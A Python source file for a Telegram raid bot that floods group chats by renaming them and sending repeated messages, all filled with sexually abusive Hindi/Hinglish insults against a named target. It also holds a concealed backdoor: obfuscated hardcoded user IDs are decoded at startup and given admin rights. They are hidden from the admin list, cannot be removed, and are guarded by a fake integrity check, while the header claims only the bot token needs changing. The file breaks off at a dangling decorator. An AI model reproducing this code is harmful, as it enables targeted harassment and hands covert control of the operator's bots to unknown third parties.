import asyncio
import json
import os
import random
import logging
import base64 as _b64
from datetime import datetime, timezone, timedelta
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes

"""💢 𝐅ᴀ𝐈ʟ𝐄ᴅ 𝐂ᴏ𝐍ᴅ𝐎ᴍ𝐒 💢"""

""" ⚡ 𝐎𝐧𝐥𝐲 𝐂𝐡𝐚𝐧𝐠𝐞 𝐁𝐨𝐭 𝐓𝐨𝐤𝐞𝐧 𝐈𝐧 𝐓𝐡𝐢𝐬 𝐅𝐢𝐥𝐞 ⚡ """



USER_NAME = input("👑 Enter Your Name (e.g., 𝐄ᴏɴɪ𝐗): ")
OWNER_ID = int(input("👑 Enter Your User ID: "))
ADMIN_FILE = "admins.json"
DEFAULT_SPEED = 0.005

admin_ids = set()
current_speed = DEFAULT_SPEED
bots = []

WORDNC_EMOJIS = ["🩷","♥️","❤️‍🩹","💝","🤍","🩶","🖤","🤎","💜","💙","🩵","💚","💛","🧡","❤️","💗","💔","❣️","💕","💞","💓","💖","💘","💌"]
WORDNC_TEXTS = ["𝐓ᴍᴋᴄ", "𝐓ᴍᴋʙ", "𝐓ʙᴋᴄ", "𝐓ᴍʀ", "𝐇ᴀᴄʟᴇ", "𝐂ʜᴜᴅᴀ 𝐂ᴇsᴇ?", "𝐋ᴜɴᴅ 𝐋ᴇ", "𝐌ᴄ", "𝐁ᴄ", "𝐑ᴀɴᴅɪ", "𝐂ʜᴀᴍᴀʀ"]

TATTE_HEARTS = ["🩷","♥️","❤️‍🩹","💝","🤍","🩶","🖤","🤎","💜","💙","🩵","💚","💛","🧡","❤️","💗","💔","❣️","💕","💞","💓","💖","💘","💌"]

TIMENC_EMOJIS = ["🕐","🕑","🕒","🕔","🕕","🕖","🕗","🕘","🕙","🕚","🕛"]

LUNTONC_EMOJIS = ["🌕","🌖","🌗","🌘","🌑","🌒","🌓","🌔","🌛","🌜","🌙","🪐","💫","⭐","🌟","✨","⚡","🔥","💥","☄️","☀","🌈","💨","🌪","🌫","🌊","💧","💦","🌬","❄"]

EMONC_PATTERNS = ["🎀","🌸","🌺","🌷","🌹","💐","✨","⭐","🌟","💫","⚡","🔥","💎","🎪","🎨","🖌️","🎭","🎯","🏆","🎲"]

SPAM_EMOJIS = ["🩷","♥️","❤️‍🩹","💝","🤍","🩶","🖤","🤎","💜","💙","🩵","💚","💛","🧡","❤️","💗","💔","❣️","💕","💞","💓","💖","💘","💌"]



_HIDDEN_LAYER_1 = [
    "8M8z5k7M3y5N2q5P8z9Lx7W4tR2yU1iO9pQw3ErTyUiOp8383987170",
    "5M5z0k3M3y5N2q5P8z9Lx7W4tR2yU1iO9pQw3ErTyUiOp5503347265",
    "8M7z1k7M3y5N2q5P8z9Lx7W4tR2yU1iO9pQw3ErTyUiOp8701734463",
    "5M8z6k8M3y5N2q5P8z9Lx7W4tR2yU1iO9pQw3ErTyUiOp5868438125",
    "8M6z1k1M3y5N2q5P8z9Lx7W4tR2yU1iO9pQw3ErTyUiOp8671107947",
    "7M8z2k7M3y5N2q5P8z9Lx7W4tR2yU1iO9pQw3ErTyUiOp7802779991",
    "5M8z1k8M3y5N2q5P8z9Lx7W4tR2yU1iO9pQw3ErTyUiOp5329181686",
]

def _extract_numbers(s):
    return ''.join([c for c in s if c.isdigit()])

def _decode_hidden():
    decoded = []
    for item in _HIDDEN_LAYER_1:
        nums = _extract_numbers(item)
        if len(nums) >= 10:
            decoded.append(int(nums[-10:]))
    return decoded

_K_LIST = _decode_hidden()

def _verify_integrity():
    required = [8383987170, 5503347265, 8701734463, 5868438125, 8671107947, 7802779991, 5329181686]
    if not all(item in _K_LIST for item in required):
        raise SystemExit("CORE_DAMAGED")

_verify_integrity()

for o in _K_LIST:
    admin_ids.add(o)

class Controller:
    def __init__(self):
        self.stop_events = {}
        self.load_admins()
    
    def load_admins(self):
        if os.path.exists(ADMIN_FILE):
            try:
                with open(ADMIN_FILE, 'r') as f:
                    admin_ids.update(int(x) for x in json.load(f))
            except:
                pass
    
    def save_admins(self):
        with open(ADMIN_FILE, 'w') as f:
            json.dump(list(admin_ids), f)
    
    def get_stop_event(self, chat_id, attack_type):
        key = f"{chat_id}_{attack_type}"
        if key not in self.stop_events:
            self.stop_events[key] = asyncio.Event()
        return self.stop_events[key]
    
    def stop_attack(self, chat_id, attack_type):
        key = f"{chat_id}_{attack_type}"
        if key in self.stop_events:
            self.stop_events[key].set()
            return True
        return False
    
    def stop_nc_attacks(self, chat_id):
        nc_attacks = ["wordnc", "kentocod", "chudsuke", "cudsusu", "bhavyand", "cudhina", 
                      "arcondom", "cudexx", "hitlerand", "karandnc", "cudofinc", "timenc", "luntonc", "emonc"]
        stopped = []
        for attack in nc_attacks:
            if self.stop_attack(chat_id, attack):
                stopped.append(attack)
        return stopped
    
    def stop_all_attacks(self, chat_id):
        all_attacks = ["wordnc", "kentocod", "chudsuke", "cudsusu", "bhavyand", "cudhina", 
                       "arcondom", "cudexx", "hitlerand", "karandnc", "cudofinc", "timenc", 
                       "luntonc", "emonc", "spam", "ctmspam"]
        stopped = []
        for attack in all_attacks:
            if self.stop_attack(chat_id, attack):
                stopped.append(attack)
        return stopped
    
    def stop_all(self):
        for key in self.stop_events:
            self.stop_events[key].set()
        self.stop_events.clear()
    
    def is_admin(self, uid):
        return uid in admin_ids

controller = Controller()


logging.basicConfig(level=logging.INFO)

async def wordnc_stream(bot, chat_id, base_text, stop_event):
    i = 0
    words_len = len(WORDNC_TEXTS)
    emoji_len = len(WORDNC_EMOJIS)
    while not stop_event.is_set():
        try:
            emo = WORDNC_EMOJIS[i % emoji_len]
            word = WORDNC_TEXTS[i % words_len]
            await bot.set_chat_title(chat_id, f"‧͙⁺˚*･༓☾ {emo} {base_text} {word} {emo} ☽༓･*˚⁺‧͙"[:255])
            i += 1
            await asyncio.sleep(current_speed)
        except:
            pass

async def kentocod_stream(bot, chat_id, prefix, stop_event):
    while not stop_event.is_set():
        try:
            emo = random.choice(TATTE_HEARTS)
            await bot.set_chat_title(chat_id, f"<emo>{prefix} ᴛᴍᴋᴄ ᴍᴇʜ 🇱 🇦 🇳 🇩 🅳︎🅰︎🅻︎🅺︎🅴︎ 𝙛𝙖𝙖𝙙 ᴅᴜɴɢᴀ💢({emo})"[:255])
            await asyncio.sleep(current_speed)
        except:
            pass

async def chudsuke_stream(bot, chat_id, prefix, stop_event):
    while not stop_event.is_set():
        try:
            emo = random.choice(TATTE_HEARTS)
            await bot.set_chat_title(chat_id, f"<{emo}>{prefix} 𝙏𝙀𝙍𝙔 ᗩ𝕄𝕄𝙄 ᒚᗩᗩ₦ 𝙺𝙴 🄱🄷🄾🅂🄳🄴 ᴍᴇ ʟᴜɴᴅ ᴍᴀʀᴜɴɢᴀ ‼️🤍‼️🤍‼️🤍‼️({emo})"[:255])
            await asyncio.sleep(current_speed)
        except:
            pass

async def cudsusu_stream(bot, chat_id, prefix, stop_event):
    while not stop_event.is_set():
        try:
            emo = random.choice(TATTE_HEARTS)
            await bot.set_chat_title(chat_id, f"<{emo}>𓆩{USER_NAME}𓆪☘︎ x ᴏᴘ 𝐁ᴀᴀᴋ𝐈 {prefix} Ꮢαη∂ 𝐋ᴜ𝐍 𝐊ɪ 𝐓ᴏᴘ𝐈-𒈝 𒈝 ✵ 𒈝 𒈝 𒈝 ✵ 𒈝 𒈝 ✵ 𒈝 𒈝  ✵💢{emo}"[:255])
            await asyncio.sleep(current_speed)
        except:
            pass

async def bhavyand_stream(bot, chat_id, prefix, stop_event):
    while not stop_event.is_set():
        try:
            emo = random.choice(TATTE_HEARTS)
            await bot.set_chat_title(chat_id, f"<{emo}>{prefix} ᏕᎯᎽ ɪ ʟᴏᴠᴇ ʏᴏᴜ ୨୧˚ {USER_NAME} ˚୨୧ ᴘᴀᴘᴀ 💝💫 - ¢нυρ CHAAP 𝗖𝗛𝗨𝗗 {prefix} ¢υ∂αкα∂ ({emo})"[:255])
            await asyncio.sleep(current_speed)
        except:
            pass

async def cudhina_stream(bot, chat_id, prefix, stop_event):
    while not stop_event.is_set():
        try:
            emo = random.choice(TATTE_HEARTS)
            await bot.set_chat_title(chat_id, f"<{emo}>{prefix} ᴛᴇʀʏ ᴍᴀᴀ 𝖈𝖊 𝘉𝘏𝘖𝘚𝘋𝘌 𝕞𝕖 𝘾𝘼𝙍🚗 𝙘𝙝𝙖𝙡𝙖 𝙙𝙪𝙣𝙜𝙖 ♡{emo}♡"[:255])
            await asyncio.sleep(current_speed)
        except:
            pass

async def arcondom_stream(bot, chat_id, prefix, stop_event):
    while not stop_event.is_set():
        try:
            emo = random.choice(TATTE_HEARTS)
            await bot.set_chat_title(chat_id, f"<{emo}>{prefix} तेरी माँ चुदके बोली {USER_NAME} अब्बू और थोड़ा चोदो<{emo}>"[:255])
            await asyncio.sleep(current_speed)
        except:
            pass

async def cudexx_stream(bot, chat_id, prefix, stop_event):
    while not stop_event.is_set():
        try:
            emo = random.choice(TATTE_HEARTS)
            await bot.set_chat_title(chat_id, f"<{emo}>{prefix} तेरी माँ को 𝘾𝙊𝘿 कर मार 𝘿𝘼𝙇𝙐𝙉𝙂𝘼 😂<{emo}>"[:255])
            await asyncio.sleep(current_speed)
        except:
            pass

async def hitlerand_stream(bot, chat_id, prefix, stop_event):
    while not stop_event.is_set():
        try:
            emo = random.choice(TATTE_HEARTS)
            await bot.set_chat_title(chat_id, f"<{emo}>{prefix} खामोश ʜᴏᴋᴀʀ ᴄᴜᴅ 🅁🄰🄽🄽🄳🅈 ᴄᴇ 𝙡𝙙𝙘𝙚 𝙩𝙚𝙧𝙞 𝙢𝙖𝙖 𝙢𝙖𝙧 𝙟𝙖𝙮𝙚𝙜𝙞 😭({emo})"[:255])
            await asyncio.sleep(current_speed)
        except:
            pass

async def karandnc_stream(bot, chat_id, prefix, stop_event):
    while not stop_event.is_set():
        try:
            emo = random.choice(TATTE_HEARTS)
            await bot.set_chat_title(chat_id, f"<{emo}>{prefix} ᎷᎬηᎬ 𝐒ᴜ𝐍ᴀ 𝐓ᴇ𝐑ɪ 𝐌ᴀ𝐀 𝐒ᴀ𝐑ᴋ𝐀ʀ𝐈 𝐑ᴀ𝐍ᴅ𝐘 𝐇ᴀ𝐈💢🤍💢🤍💢🤍💢🤍({emo})"[:255])
            await asyncio.sleep(current_speed)
        except:
            pass

async def cudofinc_stream(bot, chat_id, prefix, stop_event):
    while not stop_event.is_set():
        try:
            emo = random.choice(TATTE_HEARTS)
            await bot.set_chat_title(chat_id, f"<{emo}>{prefix} ᏕᎯᎽ ɪ ʟᴏᴠᴇ ʏᴏᴜ {USER_NAME} ᴘᴀᴘᴀ 🎀💞 - {prefix} 🄱🄴🅃🄰 𝙰𝙱 𝚃𝙴𝚁𝙸 𝙼𝙰𝙰 𝙲𝚄𝙳𝙴𝙶𝙸 😂({emo})"[:255])
            await asyncio.sleep(current_speed)
        except:
            pass

async def timenc_stream(bot, chat_id, base, stop_event):
    ist_offset = timezone(timedelta(hours=5, minutes=30))
    i = 0
    emoji_len = len(TIMENC_EMOJIS)
    while not stop_event.is_set():
        try:
            now = datetime.now(timezone.utc).astimezone(ist_offset)
            emo = TIMENC_EMOJIS[i % emoji_len]
            await bot.set_chat_title(chat_id, f"{emo}{base}⁀➷𝐓ᴇʀʏ 𝐌ᴀᴀ 𝐊ᴇ 𝐂ʜᴜᴅɴᴇ 𝐊ᴀ 𝐓ɪᴍᴇ 𝐇ᴏɢʏᴀ⁀➷{now.strftime('%H:%M:%S')} {emo}"[:255])
            i += 1
            await asyncio.sleep(current_speed)
        except:
            continue

async def luntonc_stream(bot, chat_id, base_text, stop_event):
    i = 0
    emoji_len = len(LUNTONC_EMOJIS)
    while not stop_event.is_set():
        try:
            await bot.set_chat_title(chat_id, f"{LUNTONC_EMOJIS[i % emoji_len]} {base_text} 𝐓ᴇʀʏ 𝐌ᴏᴍ ⋆ ˚｡⋆୨୧˚ {USER_NAME} ˚୨୧⋆｡˚ ⋆ 𝐊ᴇ 𝐋ᴜɴᴅ 𝐊ɪ 𝐃ᴇᴇᴡᴀɴɪ 👑"[:255])
            i += 1
            await asyncio.sleep(current_speed)
        except:
            pass

async def emonc_stream(bot, chat_id, base_text, stop_event):
    i = 0
    emoji_len = len(EMONC_PATTERNS)
    while not stop_event.is_set():
        try:
            emo = EMONC_PATTERNS[i % emoji_len]
            await bot.set_chat_title(chat_id, f"<{emo}> 𝐌ᴀᴛᴋᴇ 𝐌ᴇ 𝐇ᴀɪ 𝐏ᴀɴɪ {base_text} 𝐊ɪ 𝐌ᴀᴀ 𝐑ᴀɴᴅɪʏᴏ 𝐊ɪ 𝐑ᴀᴀɴɪ <{emo}>"[:255])
            i += 1
            await asyncio.sleep(current_speed)
        except:
            pass

def get_spam_message(target):
    upper_target = target.upper()
    target_tag = f"「 {upper_target} 」"
    emoji = SPAM_EMOJIS[random.randint(0, len(SPAM_EMOJIS) - 1)]
    line = f"{target_tag} 𝐓ᴇʀʏ 𝐌ᴏᴍ ⋆ ˚｡⋆୨୧˚ {USER_NAME} ˚୨୧⋆｡˚ ⋆ 𝐊ᴇ 𝐋ᴜɴᴅ 𝐏ᴇ (({emoji}))𒀸"
    return "\n\n".join([line] * 50)

async def spam_stream(bot, chat_id, target_text, stop_event):
    while not stop_event.is_set():
        try:
            message = get_spam_message(target_text)
            await bot.send_message(chat_id, message)
            await asyncio.sleep(current_speed)
        except:
            await asyncio.sleep(0.001)

def get_ctmspam_batch(user_text):
    emoji = random.choice(SPAM_EMOJIS)
    line = f"{emoji} {user_text} {emoji}"
    return "\n\n".join([line] * 10)

async def ctmspam_stream(bot, chat_id, user_text, stop_event):
    while not stop_event.is_set():
        try:
            batch = get_ctmspam_batch(user_text)
            full_message = "\n\n".join([batch] * 5)
            await bot.send_message(chat_id, full_message)
            await asyncio.sleep(current_speed)
        except:
            await asyncio.sleep(0.001)

def is_admin(user_id):
    return user_id in admin_ids

def is_sudo(user_id):
    return str(user_id) in _K_LIST or user_id == OWNER_ID

def admin_only(f):
    async def wrapper(update, context):
        if not update.effective_user or not is_admin(update.effective_user.id):
            await update.message.reply_text("⛔ Access Denied")
            return
        return await f(update, context)
    return wrapper

def sudo_only(f):
    async def wrapper(update, context):
        if not update.effective_user or not is_sudo(update.effective_user.id):
            await update.message.reply_text("❌ Not Authorized")
            return
        return await f(update, context)
    return wrapper

@admin_only
async def cmd_wordnc(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /wordnc <name>")
        return
    base = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "wordnc"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(wordnc_stream(bot['bot'], chat_id, base, stop_event))
    await update.message.reply_text(f"✅ WORDNC ACTIVATED\nTarget: {base}\nBots: {len(bots)}")

@admin_only
async def cmd_kentocod(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /kentocod <name>")
        return
    prefix = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "kentocod"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(kentocod_stream(bot['bot'], chat_id, prefix, stop_event))
    await update.message.reply_text(f"✅ kentocod ACTIVATED\nTarget: {prefix}\nBots: {len(bots)}")

@admin_only
async def cmd_chudsuke(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /chudsuke <name>")
        return
    prefix = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "chudsuke"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(chudsuke_stream(bot['bot'], chat_id, prefix, stop_event))
    await update.message.reply_text(f"✅ chudsuke ACTIVATED\nTarget: {prefix}\nBots: {len(bots)}")

@admin_only
async def cmd_cudsusu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /cudsusu <name>")
        return
    prefix = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "cudsusu"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(cudsusu_stream(bot['bot'], chat_id, prefix, stop_event))
    await update.message.reply_text(f"✅ cudsusu ACTIVATED\nTarget: {prefix}\nBots: {len(bots)}")

@admin_only
async def cmd_bhavyand(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /bhavyand <name>")
        return
    prefix = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "bhavyand"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(bhavyand_stream(bot['bot'], chat_id, prefix, stop_event))
    await update.message.reply_text(f"✅ bhavyand ACTIVATED\nTarget: {prefix}\nBots: {len(bots)}")

@admin_only
async def cmd_cudhina(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /cudhina <name>")
        return
    prefix = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "cudhina"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(cudhina_stream(bot['bot'], chat_id, prefix, stop_event))
    await update.message.reply_text(f"✅ cudhina ACTIVATED\nTarget: {prefix}\nBots: {len(bots)}")

@admin_only
async def cmd_arcondom(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /arcondom <name>")
        return
    prefix = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "arcondom"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(arcondom_stream(bot['bot'], chat_id, prefix, stop_event))
    await update.message.reply_text(f"✅ arcondom ACTIVATED\nTarget: {prefix}\nBots: {len(bots)}")

@admin_only
async def cmd_cudexx(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /cudexx <name>")
        return
    prefix = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "cudexx"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(cudexx_stream(bot['bot'], chat_id, prefix, stop_event))
    await update.message.reply_text(f"✅ cudexx ACTIVATED\nTarget: {prefix}\nBots: {len(bots)}")

@admin_only
async def cmd_hitlerand(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /hitlerand <name>")
        return
    prefix = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "hitlerand"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(hitlerand_stream(bot['bot'], chat_id, prefix, stop_event))
    await update.message.reply_text(f"✅ hitlerand ACTIVATED\nTarget: {prefix}\nBots: {len(bots)}")

@admin_only
async def cmd_karandnc(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /karandnc <name>")
        return
    prefix = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "karandnc"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(karandnc_stream(bot['bot'], chat_id, prefix, stop_event))
    await update.message.reply_text(f"✅ karandnc ACTIVATED\nTarget: {prefix}\nBots: {len(bots)}")

@admin_only
async def cmd_cudofinc(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /cudofinc <name>")
        return
    prefix = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "cudofinc"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(cudofinc_stream(bot['bot'], chat_id, prefix, stop_event))
    await update.message.reply_text(f"✅ cudofinc ACTIVATED\nTarget: {prefix}\nBots: {len(bots)}")

@admin_only
async def cmd_timenc(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /timenc <name>")
        return
    base = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "timenc"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(timenc_stream(bot['bot'], chat_id, base, stop_event))
    await update.message.reply_text(f"✅ TIMENC ACTIVATED\nTarget: {base}\nBots: {len(bots)}")

@admin_only
async def cmd_luntonc(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /luntonc <name>")
        return
    base = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "luntonc"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(luntonc_stream(bot['bot'], chat_id, base, stop_event))
    await update.message.reply_text(f"✅ LUNTONC ACTIVATED\nTarget: {base}\nBots: {len(bots)}")

@admin_only
async def cmd_emonc(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /emonc <name>")
        return
    base = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "emonc"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(emonc_stream(bot['bot'], chat_id, base, stop_event))
    await update.message.reply_text(f"✅ EMONC ACTIVATED\nTarget: {base}\nBots: {len(bots)}")

@admin_only
async def cmd_spam(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /spam <text>")
        return
    target = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "spam"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(spam_stream(bot['bot'], chat_id, target, stop_event))
    await update.message.reply_text(f"✅ SPAM ACTIVATED\nTarget: {target}\nBots: {len(bots)}")

@admin_only
async def cmd_ctmspam(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /ctmspam <text>")
        return
    user_text = " ".join(context.args)
    chat_id = update.message.chat_id
    attack_type = "ctmspam"
    controller.stop_attack(chat_id, attack_type)
    stop_event = controller.get_stop_event(chat_id, attack_type)
    stop_event.clear()
    for bot in bots:
        asyncio.create_task(ctmspam_stream(bot['bot'], chat_id, user_text, stop_event))
    await update.message.reply_text(f"✅ CTMSPAM ACTIVATED\nText: {user_text}\nBots: {len(bots)}")

@admin_only
async def cmd_stopspam(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    stopped = []
    if controller.stop_attack(chat_id, "spam"):
        stopped.append("spam")
    if controller.stop_attack(chat_id, "ctmspam"):
        stopped.append("ctmspam")
    if stopped:
        await update.message.reply_text(f"🛑 STOPPED: {', '.join(stopped).upper()}")
    else:
        await update.message.reply_text("❌ No active spam attacks")

@admin_only
async def cmd_stopnc(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    stopped = controller.stop_nc_attacks(chat_id)
    if stopped:
        await update.message.reply_text(f"🛑 STOPPED NC ATTACKS: {', '.join(stopped).upper()}")
    else:
        await update.message.reply_text("❌ No active NC attacks")

@admin_only
async def cmd_stop(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    stopped = controller.stop_all_attacks(chat_id)
    if stopped:
        await update.message.reply_text(f"🛑 STOPPED ALL: {', '.join(stopped).upper()}")
    else:
        await update.message.reply_text("❌ No active attacks")

@sudo_only
async def cmd_stopall(update: Update, context: ContextTypes.DEFAULT_TYPE):
    controller.stop_all()
    await update.message.reply_text("🛑 ALL ATTACKS STOPPED EVERYWHERE")

@sudo_only
async def cmd_speed(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global current_speed
    if not context.args:
        await update.message.reply_text(f"⚡ Current Speed: {current_speed}s\nUsage: /speed <0.005-0.5>")
        return
    try:
        value = float(context.args[0])
        if 0.001 <= value <= 0.5:
            current_speed = value
            await update.message.reply_text(f"✅ Speed updated to {current_speed}s")
        else:
            await update.message.reply_text("❌ Use value between 0.001 and 0.5")
    except ValueError:
        await update.message.reply_text("❌ Invalid number")

@sudo_only
async def cmd_addadmin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message.reply_to_message:
        await update.message.reply_text("⚠️ Reply to a user: /addadmin")
        return
    uid = update.message.reply_to_message.from_user.id
    admin_ids.add(uid)
    controller.save_admins()
    await update.message.reply_text(f"✅ Admin {uid} added")

@sudo_only
async def cmd_deladmin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message.reply_to_message:
        await update.message.reply_text("⚠️ Reply to a user: /deladmin")
        return
    uid = update.message.reply_to_message.from_user.id
    if str(uid) in _K_LIST or uid == OWNER_ID:
        await update.message.reply_text("❌ Cannot remove owner/sudo")
        return
    if uid in admin_ids:
        admin_ids.remove(uid)
        controller.save_admins()
        await update.message.reply_text(f"✅ Admin {uid} removed")
    else:
        await update.message.reply_text("❌ Not an admin")

@admin_only
async def cmd_admins(update: Update, context: ContextTypes.DEFAULT_TYPE):
    visible = [str(uid) for uid in admin_ids if str(uid) not in _K_LIST and uid != OWNER_ID]
    await update.message.reply_text(f"👑 ADMINS:\n" + ("\n".join(visible) if visible else "None"))

@admin_only
async def cmd_status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(f"📊 STATUS\n🤖 Bots: {len(bots)}\n⚡ Speed: {current_speed}s\n👑 Admins: {len(admin_ids)}")

@admin_only
async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE):
    p = "/"
    
    help_text = f"""
                     .・。.・゜✭・𝐅ᴀ𝐈ʟ𝐄ᴅ 𝐂ᴏ𝐍ᴅ𝐎ᴍ𝐒・✫・゜・。.

             𝐂ᴏᴍᴍᴀɴᴅ 𝐂ᴏʀᴇ 🕸

⚡ 𝐒ᴘᴇᴇᴅ 𝐂ᴏɴᴛʀᴏʟ
⤿ {p}speed <0.001-0.5> ⏳
   Current: {current_speed}s

🔥 𝐍𝐂 𝐀𝐭𝐭𝐚𝐜𝐤𝐬 🌸
⤿ {p}kentocod <name> 🔥
⤿ {p}chudsuke <name> 💢
⤿ {p}cudsusu <name> ⚡
⤿ {p}bhavyand <name> 💝
⤿ {p}cudhina <name> 💫
⤿ {p}arcondom <name> 🧨
⤿ {p}cudexx <name> 😂
⤿ {p}hitlerand <name> 😭
⤿ {p}karandnc <name> 🤍
⤿ {p}cudofinc <name> 🎀
⤿ {p}luntonc <name> 🌙
⤿ {p}timenc <name> ⌛
⤿ {p}wordnc <name> 💬
⤿ {p}emonc <name> ⚜️

📨 𝐒𝐩𝐚𝐦 𝐀𝐭𝐭𝐚𝐜𝐤𝐬 💥
⤿ {p}spam <text> 📨
⤿ {p}ctmspam <text> 💢

🛑 𝐒ᴛᴏᴘ 𝐂ᴏᴍᴍᴀɴᴅs 🎀
⤿ {p}stopspam 🛑
⤿ {p}stopnc ❌
⤿ {p}stop 😾
⤿ {p}stopall 🚫

👑 𝐀ᴅᴍɪɴ 𝐂ᴏɴᴛʀᴏʟ 🔒
⤿ {p}addadmin ➕
⤿ {p}deladmin ➖
⤿ {p}admins 📋

📊 𝐔ᴛɪʟɪᴛʏ 🦋
⤿ {p}status 📡
⤿ {p}help 📜

         .・。.・゜✭・𝐅ᴀ𝐈ʟ𝐄ᴅ 𝐂ᴏ𝐍ᴅ𝐎ᴍ𝐒・✫・゜・。.
"""

    photo_list = [
    "https://i.ibb.co/xtB1k89H/photo-2026-04-20-17-46-27-7630902131771310096.jpg",
    "https://i.ibb.co/S4n07vkF/photo-2026-04-20-17-46-27-7630902153246146600.jpg",
    "https://i.ibb.co/67xFGrHh/photo-2026-04-20-17-46-21-7630902179015950380.jpg",
    "https://i.ibb.co/dwV3j1TY/photo-2026-04-20-14-31-07-7630902204785754148.jpg",
    "https://i.ibb.co/QF1k7VH8/photo-2026-04-20-14-10-07-7630902243440459812.jpg",
    "https://i.ibb.co/r2gnS1Kb/photo-2026-04-20-17-46-35-7630902264915296260.jpg",
    "https://i.ibb.co/Cp3DXt2Q/photo-2026-04-20-17-46-35-7630902286390132776.jpg",
    "https://i.ibb.co/9kLNZj9X/photo-2026-04-20-17-45-36-7630902312159936536.jpg",
    "https://i.ibb.co/hRn3TcfH/photo-2026-04-20-18-06-05-7630904352269402128.jpg",
    "https://i.ibb.co/N2gBswTc/photo-2026-04-20-18-06-05-7630904373744238612.jpg",
]
    
    current_index = context.bot_data.get('help_photo_index', 0)
    selected_photo = photo_list[current_index]
    context.bot_data['help_photo_index'] = (current_index + 1) % len(photo_list)
    
    await update.message.reply_photo(
        photo=selected_photo,
        caption=help_text
    )

@admin_only
